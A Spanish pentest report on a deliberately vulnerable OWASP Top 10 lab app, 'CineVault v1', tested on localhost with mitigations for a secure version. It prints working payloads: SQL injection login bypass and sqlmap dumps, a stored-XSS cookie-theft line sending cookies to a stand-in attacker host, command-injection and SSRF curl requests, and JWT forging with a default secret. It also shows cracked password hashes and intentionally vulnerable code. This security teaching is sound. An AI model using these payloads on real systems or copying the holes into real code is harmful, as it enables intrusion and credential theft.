# Documentación de Vulnerabilidades - CineVault v1 (Vulnerable)

> Proyecto de ciberseguridad basado en OWASP Top 10.
> Esta documentación describe las vulnerabilidades intencionales implementadas en **CineVault v1-vulnerable** según el prompt del proyecto, con su ubicación exacta en el código, payloads de explotación y mitigación referenciando la versión segura (v2).
>
> **Estado: todas las vulnerabilidades fueron explotadas y confirmadas** durante una campaña de pentest real (Jul 31 – Ago 01, 2026) contra `http://localhost:3000`. La campaña completa está documentada en [`tests/guia-penetracion-v1.md`](../../tests/guia-penetracion-v1.md) y todas las evidencias (nmap, nikto, sqlmap, explotación manual, forja de JWT) se encuentran en [`tests/pentest-v1/evidencias/`](../../tests/pentest-v1/evidencias/). Cada sección de este documento incluye el **resultado real obtenido**.

---

## 1. Resumen Ejecutivo

| # | Vulnerabilidad               | Categoría OWASP | Severidad          | Ubicación principal                                |
| - | ---------------------------- | ---------------- | ------------------ | --------------------------------------------------- |
| 1 | SQL Injection                | A03 Injection    | **Crítica** | `server.js:165` (login) + 9 endpoints más        |
| 2 | Stored XSS                   | A03 Injection    | **Alta**     | `views/movie-detail.ejs:113`, `server.js:336`   |
| 3 | Broken Access Control (IDOR) | A01              | **Alta**     | `server.js:250-291` (`GET /perfil/:id`)         |
| 4 | Authentication Failure       | A07              | **Alta**     | `server.js:43-52`, `server.js:191-194`          |
| 5 | Cryptographic Failure (MD5)  | A02              | **Alta**     | `server.js:65-67`, `server.js:223-224`          |
| 6 | RCE / Command Injection      | A03 Injection    | **Crítica** | `server.js:452` (`POST /thumbnail`)             |
| 7 | SSRF                         | A10              | **Alta**     | `server.js:415-436` (`POST /import-image`)      |
| 8 | Security Misconfiguration    | A05              | **Media**    | `server.js:171, 229, 264, 279, 506, 631, 642-645` |

**Hallazgos adicionales detectados** (más allá del prompt):

| #  | Vulnerabilidad                                   | Categoría OWASP | Severidad          | Ubicación                 |
| -- | ------------------------------------------------ | ---------------- | ------------------ | -------------------------- |
| 9  | JWT forjable (secret débil) → escalada a admin | A07 / A01        | **Crítica** | `server.js:81, 186`      |
| 10 | CSRF (sin tokens,`sameSite:false`)             | A01              | **Media**    | `server.js:48-51`        |
| 11 | Escritura de archivos arbitraria                 | A03              | **Alta**     | `server.js:426-429`      |
| 12 | Divulgación de información / secrets en repo   | A05              | **Media**    | `.env`, `server.js:21` |

---

## 2. Alcance

- **Aplicación**: CineVault v1-vulnerable (Node.js + Express + EJS + MySQL 8)
- **Objetivo**: `http://localhost:3000` (puerto configurable vía `.env`)
- **Metodología**: OWASP Top 10 (2021)
- **Herramientas**: sqlmap, Burp Suite, Nmap, Nikto, OWASP ZAP, curl, Kali Linux
- **Naturaleza**: Solo laboratorio de pentest. NO aplicar controles de seguridad en esta versión.
- **Almacén de datos**: MySQL 8.4.11 en contenedor Docker `cinevault-mysql` (puerto `3306`), seed limpio en `database/cinevault_v1.sql`.
- **Guía y evidencias**: campaña completa en `tests/guia-penetracion-v1.md`; evidencias en `tests/pentest-v1/evidencias/`; scripts reproducibles en `tests/pentest-v1/` (`01-reconocimiento-nmap.ps1` … `05-forja-jwt.ps1`).
- **Pruebas funcionales**: suite automatizada en `v1-vulnerable/tests/` (sección 7) que valida que la aplicación es funcional y, por tanto, las vulnerabilidades son alcanzables.

---

## 3. Hallazgos Principales

### 3.1 SQL Injection — A03 Injection (Crítica)

**Descripción**: La entrada del usuario se concatena directamente en sentencias SQL sin usar prepared statements ni escape. Permite inyección en 10 endpoints y extraer toda la base de datos con sqlmap.

**Ubicaciones**:

| Endpoint                            | Línea                      | Consulta vulnerable                                                                      |
| ----------------------------------- | --------------------------- | ---------------------------------------------------------------------------------------- |
| `POST /login`                     | `server.js:165`           | `SELECT * FROM usuarios WHERE email='${email}' AND password=MD5('${password}')`        |
| `POST /registro`                  | `server.js:224`           | `INSERT INTO usuarios ... VALUES ('${email}', '${passwordHash}', '${nombre}', 'user')` |
| `GET /perfil/:id`                 | `server.js:259`           | `... FROM usuarios WHERE id = ${userId}`                                               |
| `GET /perfil/:id`                 | `server.js:274`           | `... WHERE f.usuario_id = ${userId}`                                                   |
| `GET /pelicula/:id`               | `server.js:306`           | `... WHERE c.pelicula_id_tmdb = ${movieId}`                                            |
| `POST /pelicula/:id/comentario`   | `server.js:336`           | `INSERT INTO comentarios ... VALUES (${currentUser.id}, ${movieId}, '${texto}')`       |
| `POST /comentario/:id/reportar`   | `server.js:359`           | `INSERT INTO reportes ... VALUES (${commentId}, ${currentUser.id}, '${motivo}')`       |
| `POST /pelicula/:id/favorito`     | `server.js:386, 396, 402` | `SELECT/DELETE/INSERT ... ${currentUser.id} ... ${movieId}`                            |
| `POST /admin/users/:id/block`     | `server.js:526`           | `UPDATE usuarios SET bloqueado = TRUE WHERE id = ${req.params.id}`                     |
| `POST /admin/comments/:id/delete` | `server.js:570`           | `DELETE FROM comentarios WHERE id = ${req.params.id}`                                  |
| `POST /admin/reports/:id/resolve` | `server.js:612`           | `UPDATE reportes SET estado = 'resuelto' WHERE id = ${req.params.id}`                  |

**Payload de explotación (bypass de autenticación)**:

```
POST /login
email=' OR '1'='1'-- -&password=x
```

**Explotación automatizada con sqlmap**:

```bash
# Request pre-capturada del POST /login
sqlmap -r tests/pentest-v1/login-request.txt -p email --technique=BE --dbs --batch
sqlmap -r tests/pentest-v1/login-request.txt -p email --technique=BE -D cinevault -T usuarios --dump --batch
```

**Resultado real obtenido** (evidencia `tests/pentest-v1/evidencias/04-sqlmap-resumen.txt`, `04-sqlmap.txt` y `sqlmap-out/`):

- **Detección**: el parámetro `email` es inyectable con dos técnicas — **boolean-based blind** (`AND 7852=7852`) y **error-based** `EXTRACTVALUE` (MySQL ≥ 5.1).
- **`--dbs`**: se enumeraron `cinevault`, `information_schema`, `mysql`, `performance_schema`, `sys`.
- **Dump de `usuarios`**: `sqlmap-out/localhost/dump/cinevault/usuarios.csv` con las credenciales (véase §3.5).
- **Bypass manual de login**: `302` → `Location: /perfil/1` con token firmado `rol:"admin"` (escalada a administrador sin credenciales; evidencia `03-explotacion-manual.txt`).

**Mitigación (v2)**: Prepared statements / parametrización (`pool.execute()`, `?` placeholders).

---

### 3.2 Stored XSS — A03 Injection (Alta)

**Descripción**: El comentario se almacena sin sanitizar (`server.js:336`) y se renderiza con `<%- ... %>` (sin escapar) en `views/movie-detail.ejs:113`. Al ser la cookie de sesión `httpOnly:false`, el atacante puede robar el token JWT.

**Ubicación**: `views/movie-detail.ejs:113`, `server.js:336`

**Código vulnerable**:

```html
<!-- views/movie-detail.ejs:113 -->
<!-- VULNERABLE: el comentario se renderiza SIN escapar (Stored XSS) -->
<p><%- comment.texto %></p>
```

**Payload**:

```html
<script>alert(document.cookie)</script>
```

**Flujo del ataque**:

1. Usuario autenticado envía el comentario: `POST /pelicula/550/comentario`
2. El servidor lo guarda tal cual: `INSERT INTO comentarios ... '${texto}'`
3. Cualquier visitante de `/pelicula/550` ejecuta el script.
4. Combinado con cookie `httpOnly:false`, el payload roba la sesión: `<script>fetch('http://attacker/c?c='+document.cookie)</script>`.

**Resultado real obtenido** (evidencia `tests/pentest-v1/evidencias/03-explotacion-manual.txt` y `03-xss-render.txt`):

- El payload `POST /pelicula/1/comentario` devolvió `{"success":true,"commentId":78}` y se verificó en BD que quedó **almacenado crudo** (`SELECT ... WHERE texto LIKE '%script%'` → id 78 `<script>alert(document.cookie)</script>`).
- En `/pelicula/550` el renderizado confirmó el XSS: `<p><script>alert(document.cookie)</script></p>` (comentario id 82).
- Nota: `/pelicula/1` responde `HTTP 500` (el ID no existe en TMDB); se usa `/pelicula/550` (Fight Club, responde 200).

**Mitigación (v2)**: Escape de salida (`<%= %>`), sanitización de entrada, CSP, cookies `HttpOnly`.

---

### 3.3 Broken Access Control / IDOR — A01 (Alta)

**Descripción**: Cualquier usuario autenticado puede ver el perfil de cualquier otro usuario modificando el parámetro `:id`, sin validar propiedad ni rol. La query también es inyectable.

**Ubicación**: `server.js:250-291`

**Código vulnerable**:

```js
// server.js:250-259
app.get('/perfil/:id', (req, res) => {
  const userId = req.params.id;
  const currentUser = getCurrentUser(req);
  if (!currentUser) return res.redirect('/login');
  // VULN: No se valida propiedad ni rol -> /perfil/1, /perfil/2, etc.
  const query = `SELECT id, email, nombre, rol, creado_en FROM usuarios WHERE id = ${userId}`;
```

**Explotación**:

```bash
curl -s -b cookies.txt http://127.0.0.1:3000/perfil/1
curl -s -b cookies.txt http://127.0.0.1:3000/perfil/2   # perfil de otro usuario
```

**Evidencia esperada**: La vista `profile.ejs:50-53` muestra el aviso *"Estás viendo el perfil de otro usuario (IDOR)"*.

**Resultado real obtenido** (evidencia `tests/pentest-v1/evidencias/03-explotacion-manual.txt`):

- Login como `usuario2@cinevault.com` / `password` → token `id:3, rol:user`.
- `GET /perfil/1` con la cookie de un usuario normal devolvió **`HTTP 200`** y expuso el perfil del administrador: `<div class="email">admin@cinevault.com</div>`.

**Mitigación (v2)**: Middleware RBAC + validación de propietario (`req.user.id === parseInt(req.params.id)`).

---

### 3.4 Authentication Failure — A07 (Alta)

**Descripción**: Configuración de sesión y autenticación débil: secret por defecto conocido, cookie accesible desde JS, `sameSite:false`, sin rate-limit ni bloqueo en login, cookie JWT sin flags seguros.

**Ubicación**: `server.js:43-52`, `server.js:191-194`

**Código vulnerable**:

```js
// server.js:43-52
app.use(session({
  secret: process.env.SESSION_SECRET || 'cinevault-secret-key',  // secret por defecto
  resave: true,
  saveUninitialized: true,
  cookie: {
    httpOnly: false,  // accesible desde JS -> robo de sesión
    maxAge: 24 * 60 * 60 * 1000,
    sameSite: false   // permite CSRF
  }
}));

// server.js:191-194
res.cookie('token', token, { httpOnly: false, maxAge: 24 * 60 * 60 * 1000 });
```

**Fallas**:

- Sin rate-limiting ni bloqueo de cuentas → fuerza bruta.
- Cookie de sesión y JWT sin `HttpOnly`, `Secure`, `SameSite`.
- Secretos por defecto conocidos.
- Sesión fijación posible (`saveUninitialized: true`, sin regeneración).

**Explotación**: fuerza bruta con Burp Intruder/hydra sobre `POST /login`.

**Resultado real obtenido** (evidencias `tests/pentest-v1/evidencias/01-nmap.txt` y `02-nikto.txt`):

- Nmap (`--script=http-headers`): cabecera `X-Powered-By: Express` y cookie `connect.sid` **sin** `HttpOnly`, `SameSite` ni `Secure`.
- Nikto: *"Cookie connect.sid created without the secure flag"* y *"without the httponly flag"*.
- El SQLi del login (§3.1) confirmó además la ausencia total de rate-limit/bloqueo: se usó sqlmap en el mismo endpoint.

**Mitigación (v2)**: Rate limiting (express-rate-limit), cookies `HttpOnly`/`Secure`/`SameSite`, secrets generados de forma segura, bloqueo tras intentos fallidos.

---

### 3.5 Cryptographic Failure — A02 (Alta)

**Descripción**: Las contraseñas se almacenan como MD5 sin salt. MD5 es un hash rápido y sin salt, vulnerable a diccionarios y tablas rainbow. Además se usa MD5 dentro de la propia consulta SQL.

**Ubicación**: `server.js:65-67`, `server.js:223-224`, `server.js:165`

**Código vulnerable**:

```js
// server.js:65-67
function generateMD5Hash(password) {
  return crypto.createHash('md5').update(password).digest('hex');
}

// server.js:224
const passwordHash = generateMD5Hash(password);
const query = `INSERT INTO usuarios (email, password, nombre, rol) VALUES ('${email}', '${passwordHash}', '${nombre}', 'user')`;
```

**Explotación**: Tras el dump con sqlmap, crackear hashes MD5 con john/hashcat o comparar contra tablas rainbow.

**Resultado real obtenido** (evidencia `tests/pentest-v1/evidencias/04-sqlmap-resumen.txt` y `sqlmap-out/localhost/dump/cinevault/usuarios.csv`):

| id | email | rol | hash MD5 almacenado | descifrado |
| -- | ----- | --- | ------------------- | ---------- |
| 1 | admin@cinevault.com | admin | `21232f297a57a5a743894a0e4a801fc3` | `admin` |
| 3 | usuario2@cinevault.com | user | `5f4dcc3b5aa765d61d8327deb882cf99` | `password` |
| 4 | test@cinevault.com | user | `098f6bcd4621d373cade4e832627b4f6` | `test` |
| 2 | usuario1@cinevault.com | user | `25280d36524a8df9d679d549677579726` | *(no descifrado)* |

sqlmap descifró 3 de 4 hashes MD5 sin salt (diccionario/rainbow). Con `admin/admin` se accede directamente al panel de administración.

**Mitigación (v2)**: `bcrypt` con salt (cost factor 12+).

---

### 3.6 RCE / Command Injection — A03 Injection (Crítica)

**Descripción**: El módulo de generación de miniaturas concatena la entrada del usuario en un comando `exec()`, permitiendo ejecución remota de comandos en el servidor. Además, el comando, stdout y stderr se devuelven al cliente.

**Ubicación**: `server.js:444-465`

**Código vulnerable**:

```js
// server.js:452
const cmd = 'ffmpeg -i "' + archivo + '" -frames:v 1 thumb.jpg';
exec(cmd, (error, stdout, stderr) => { ... });
```

**Payloads**:

```bash
# Linux
curl -X POST http://127.0.0.1:3000/thumbnail --data-urlencode 'archivo=x.mp4"; whoami; echo "'
# Windows
curl -X POST http://127.0.0.1:3000/thumbnail --data-urlencode 'archivo=x.mp4" & whoami & echo "'
```

**Evidencia esperada**: `stdout` con el usuario del sistema operativo (RCE confirmado).

**Resultado real obtenido** (evidencia `tests/pentest-v1/evidencias/03-explotacion-manual.txt`):

```
POST /thumbnail  archivo=x.mp4" & whoami & echo "
→ {"success":true,"cmd":"ffmpeg -i \"x.mp4\" & whoami & echo \"\" -frames:v 1 thumb.jpg",
   "stdout":"terry-rex\\microsoft\r\n\"\" -frames:v 1 thumb.jpg\r\n",
   "stderr":"\"ffmpeg\" no se reconoce ..."}
```

La salida de `whoami` (`terry-rex\microsoft`) se devuelve al atacante en `stdout` → **ejecución remota de comandos confirmada** (la inyección funciona aunque `ffmpeg` no esté instalado). Además, `cmd`, `stdout` y `stderr` se exponen al cliente.

**Mitigación (v2)**: `execFile()` con argumentos separados + validación allowlist de nombres de archivo.

---

### 3.7 SSRF — A10 (Alta)

**Descripción**: `POST /import-image` descarga cualquier URL sin validar dominios ni IPs. Permite acceder a servicios internos (`localhost`, IP privadas, metadatos cloud `169.254.169.254`) y exfiltrar su contenido. Además, escribe el contenido descargado a `public/uploads` sin validar tipo (escritura arbitraria de archivos).

**Ubicación**: `server.js:415-436`

**Código vulnerable**:

```js
// server.js:424
const response = await axios.get(url, { responseType: 'arraybuffer', timeout: 5000 });
const filename = crypto.randomBytes(8).toString('hex') + '.img';
const uploadPath = path.join(__dirname, 'public', 'uploads', filename);
fs.writeFileSync(uploadPath, response.data);   // escritura arbitraria
```

**Explotación**:

```bash
curl -s -X POST http://127.0.0.1:3000/import-image --data-urlencode "url=http://127.0.0.1:3000/health"
```

**Evidencia esperada**: La app descarga la respuesta interna (`{status:'ok',...}`) y la guarda en `public/uploads/<archivo>.img`.

**Resultado real obtenido** (evidencia `tests/pentest-v1/evidencias/03-explotacion-manual.txt`):

```
POST /import-image  url=http://127.0.0.1:3000/health
→ {"success":true,"filename":"b1891361c5999c6a.img","contentLength":54}
```

El archivo guardado en `public/uploads/b1891361c5999c6a.img` contiene la respuesta interna de `/health`:
```json
{"status":"ok","timestamp":"2026-08-01T02:45:31.860Z"}
```
Confirma acceso a servicios internos / red local a través del servidor (combinable con la escritura arbitraria de archivos de §4.3).

**Mitigación (v2)**: Validación de dominio, bloqueo de IPs privadas/internas (lista de rangos), validación de tipo de contenido.

---

### 3.8 Security Misconfiguration — A05 (Media)

**Descripción**: Errores detallados con stack trace expuestos al cliente, cabeceras HTTP inseguras (sin Helmet), sin HTTPS, `/health` filtra detalles del motor de BD, secrets por defecto en `.env`.

**Ubicaciones**:

| Línea                | Detalle                                                                                      |
| --------------------- | -------------------------------------------------------------------------------------------- |
| `server.js:171`     | Login:`<pre>` + `error.stack`                                                            |
| `server.js:229`     | Registro:`<pre>` + `error.stack`                                                         |
| `server.js:264`     | Perfil:`<pre>` + `error.stack`                                                           |
| `server.js:279`     | Favoritos perfil:`<pre>` + `error.stack`                                                 |
| `server.js:506`     | Admin users:`<pre>` + `error.stack`                                                      |
| `server.js:631`     | `/health`: `detail: error.message`                                                       |
| `server.js:642-645` | Middleware global: envía`err.stack` al cliente                                            |
| `.env`              | Secrets por defecto (DB`root/root`, SESSION_SECRET, JWT_SECRET) y TMDB API key hardcodeada |

**Código vulnerable**:

```js
// server.js:642-645
app.use((err, req, res, next) => {
  console.error(err.stack);
  res.status(500).send('<h1>Error interno del servidor</h1><pre>' + err.stack + '</pre>');
});
```

**Evidencia**: Navegando a `/health` sin BD, o forzando un error SQL, el cliente ve el stack trace completo (rutas, dependencias, versiones).

**Resultado real obtenido** (evidencias `tests/pentest-v1/evidencias/01-nmap.txt` y `02-nikto.txt`):

- Nikto v2.1.6 (Docker) sobre `http://host.docker.internal:3000` reportó: cookie `connect.sid` sin `secure` y sin `httponly`, falta `X-Frame-Options` (clickjacking), falta `X-Content-Type-Options` (MIME sniffing), `/login/` expuesto (OSVDB-3092) y *"Server leaks inodes via ETags"*.
- Nmap (`--script=http-headers`): `X-Powered-By: Express` (divulga tecnología) y métodos `GET HEAD POST OPTIONS`.

**Mitigación (v2)**: Helmet.js, errores genéricos sin stack trace, HTTPS vía Nginx reverse proxy, secrets por variables de entorno no versionadas.

---

## 4. Hallazgos Adicionales

### 4.1 JWT forjable → escalada a admin (Crítica)

**Descripción**: El JWT se firma con un secret por defecto conocido (`cinevault-jwt-secret-key`). Un atacante puede firmar su propio token con `rol: 'admin'` y acceder a todo el panel administrativo.

**Ubicación**: `server.js:81, 186`

```js
jwt.sign({ id: user.id, email: user.email, rol: user.rol || 'user' },
          process.env.JWT_SECRET || 'cinevault-jwt-secret-key', { expiresIn: '24h' });
```

**Explotación**:

```bash
# Firmar token admin con el secret conocido
TOKEN=$(node -e "console.log(require('jsonwebtoken').sign({id:1,email:'admin@cinevault.com',rol:'admin'},'cinevault-jwt-secret-key',{expiresIn:'24h'}))")
curl -s -b "token=$TOKEN" http://127.0.0.1:3000/admin/dashboard
```

**Resultado real obtenido** (evidencia `tests/pentest-v1/evidencias/05-forja-jwt.txt`, script `05-forja-jwt.ps1`):

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MSwiZW1haWwiOiJhZG1pbkBjaW5ldmF1bHQuY29tIiwicm9sIjoiYWRtaW4iLCJpYXQiOjE3ODU2MDA5MjgsImV4cCI6MTc4NTY4NzMyOH0.J-BaxMpH4hRn5dyLTrXCe6Vb0am3FJ7Oflk6t66hmFA
```

`GET /admin/dashboard` con el token forjado devolvió **`HTTP 200`** (dashboard completo del panel admin), sin pasar por login.

**Mitigación (v2)**: Secret fuerte y seguro, verificador de rol por base de datos, no confiar solo en el claim del JWT.

### 4.2 CSRF (Media)

**Descripción**: `sameSite:false` y ausencia de tokens CSRF. Un sitio malicioso puede forzar POSTs de estado (comentarios, favoritos, reportes, bloqueos, borrados) en la sesión de la víctima.

**Ubicación**: `server.js:48-51`. Endpoints POST sin protección: `/login`, `/registro`, `/pelicula/:id/comentario`, `/pelicula/:id/favorito`, `/comentario/:id/reportar`, `/admin/*`.

**Mitigación (v2)**: Tokens CSRF + `SameSite=Lax/Strict`.

### 4.3 Escritura de archivos arbitraria (Alta)

**Descripción**: `POST /import-image` escribe cualquier contenido descargado en `public/uploads/` sin validar tipo ni tamaño (posible hospedaje de malware o HTML con XSS servido por el propio dominio).

**Ubicación**: `server.js:426-429`

**Mitigación (v2)**: Validar tipo MIME, extensión, tamaño, nombre aleatorio no adivinable, servir con `Content-Disposition`/`nosniff`.

### 4.4 Divulgación de información (Media)

**Descripción**: `.env` con credenciales de BD y secrets, TMDB API key hardcodeada también en `server.js:21` y `tmdb.service.js:10`. `console.error` de errores SQL internos.

**Mitigación (v2)**: `.env` fuera del repositorio, no hardcodear claves, logging sin datos sensibles.

---

## 5. Matriz de Explotación por Herramienta

| Herramienta       | Técnica                                        | Objetivo                                                | Script de referencia                                     | Evidencia |
| ----------------- | ----------------------------------------------- | ------------------------------------------------------- | -------------------------------------------------------- | --------- |
| Nmap              | Reconocimiento / escaneo de puertos y servicios | Descubrir servicio Express en`:3000`, MySQL `:3306` | `tests/pentest-v1/01-reconocimiento-nmap.ps1`           | `evidencias/01-nmap.txt` |
| Nikto             | Escaneo de vulnerabilidades web                 | Cabeceras, archivos expuestos, misconfig                | `tests/pentest-v1/02-escaneo-nikto.ps1`                 | `evidencias/02-nikto.txt` |
| sqlmap            | SQL Injection automatizada                      | Dump de`usuarios` (credenciales MD5)                  | `tests/pentest-v1/04-sqlmap-automatizado.ps1` + `tests/pentest-v1/login-request.txt` | `evidencias/04-sqlmap.txt`, `04-sqlmap-resumen.txt`, `sqlmap-out/` |
| curl / Burp Suite | Explotación manual                             | SQLi bypass login, XSS, SSRF, RCE, IDOR                 | `tests/pentest-v1/03-explotacion-manual.ps1`            | `evidencias/03-explotacion-manual.txt`, `03-xss-render.txt` |
| node (jsonwebtoken) | Forja de JWT                                 | Escalada a admin con secret por defecto                 | `tests/pentest-v1/05-forja-jwt.ps1`                     | `evidencias/05-forja-jwt.txt` |
| OWASP ZAP         | Escaneo activo                                  | Validación cruzada de hallazgos                        | —                                                       | — |
| hashcat / john    | Cracking offline                                | Hashes MD5 dumpados (3 de 4 descifrados por sqlmap)     | —                                                       | `evidencias/sqlmap-out/localhost/dump/cinevault/usuarios.csv` |

### Cadena de explotación completa (kill chain)

```
nmap (descubrimiento) → nikto (misconfig) → sqlmap (SQLi, dump credenciales)
→ crack MD5 / login SQLi → IDOR (perfil de admin) → forjar JWT admin
→ panel admin → Stored XSS (robo de sesión) → SSRF (servicios internos)
→ RCE (command injection) → control total del servidor
```

---

## 6. Evidencias Confirmadas

Todas las evidencias se encuentran en `tests/pentest-v1/evidencias/`.

| Ataque            | Resultado confirmado                                                                     | Evidencia |
| ----------------- | --------------------------------------------------------------------------------------- | --------- |
| SQLi bypass login | `302` a `/perfil/1` con token `rol:admin`; sqlmap enumera 5 BDs y hace dump de credenciales | `03-explotacion-manual.txt`, `04-sqlmap-resumen.txt`, `sqlmap-out/localhost/dump/cinevault/usuarios.csv` |
| Stored XSS        | `alert(document.cookie)` almacenado crudo y renderizado en `/pelicula/550` (`<p><script>…</script></p>`) | `03-explotacion-manual.txt`, `03-xss-render.txt` |
| IDOR              | `GET /perfil/1` desde cuenta normal → `HTTP 200` con `admin@cinevault.com` | `03-explotacion-manual.txt` |
| RCE               | `stdout` de `whoami` (`terry-rex\microsoft`) en respuesta de `/thumbnail` | `03-explotacion-manual.txt` |
| SSRF              | Archivo `b1891361c5999c6a.img` en `public/uploads` con contenido de `http://127.0.0.1:3000/health` | `03-explotacion-manual.txt` |
| Misconfig         | Nikto: cookie sin `httponly`/`secure`, falta `X-Frame-Options`/`X-Content-Type-Options`, leak de ETag, `/login/` expuesto; `X-Powered-By: Express` | `01-nmap.txt`, `02-nikto.txt` |
| Forja JWT         | Token admin con secret por defecto → `HTTP 200` en `/admin/dashboard` | `05-forja-jwt.txt` |

---

## 7. Pruebas Funcionales Automatizadas

Para garantizar que la aplicación es **funcional** (y, por tanto, que las vulnerabilidades son alcanzables y explotables en un entorno real), el proyecto incluye una suite de pruebas funcionales sobre el servidor real levantado como proceso hijo en un puerto aleatorio (`tests/helpers/server.js`), con aserciones en MySQL (`tests/helpers/db.js`).

**Ejecución** (requiere BD en contenedor `cinevault-mysql`):

```bash
cd cinevault/v1-vulnerable
npm test   # node --test --test-concurrency=1 "tests/*.test.js"
```

| Suite | Archivo | Cobertura |
| ----- | ------- | --------- |
| Catálogo | `test-01-catalogo.test.js` | `/`, `/search`, `/pelicula/550` (integración TMDB) |
| Autenticación | `test-02-auth.test.js` | `/login`, `/registro`, `/logout` |
| Perfil | `test-03-perfil.test.js` | redirección sin sesión, perfil propio |
| Comentarios | `test-04-comentarios.test.js` | crear/reportar comentarios, 401 sin sesión |
| Favoritos | `test-05-favoritos.test.js` | agregar/quitar favoritos, 401 sin sesión |
| Administración | `test-06-admin.test.js` | 403 para usuarios, dashboard, bloqueo, borrado, resolución |
| Misceláneo | `test-07-misc.test.js` | `/health` y página 404 |

> Nota: los tests validan el comportamiento esperado de cada funcionalidad **sin** aplicar controles de seguridad; la confirmación de las vulnerabilidades es responsabilidad de la campaña de pentest documentada en las secciones 3–6.

---

## 8. Referencias

- `server.js` — backend vulnerable (Express + MySQL)
- `views/movie-detail.ejs` — Stored XSS en comentarios
- `tests/pentest-v1/` — scripts de ataque reproducibles (`01`–`05`, PowerShell) y request de sqlmap (`login-request.txt`)
- `tests/pentest-v1/evidencias/` — evidencias reales (nmap, nikto, explotación manual, sqlmap, forja JWT)
- `tests/guia-penetracion-v1.md` — guía de pruebas de penetración con resultados reales
- `tests/` — suite de pruebas funcionales automatizadas (sección 7)
- `database/cinevault_v1.sql` — dump de la BD vulnerable (seed original)
- `v2-secure` — versión corregida (validar que los mismos ataques fallan)
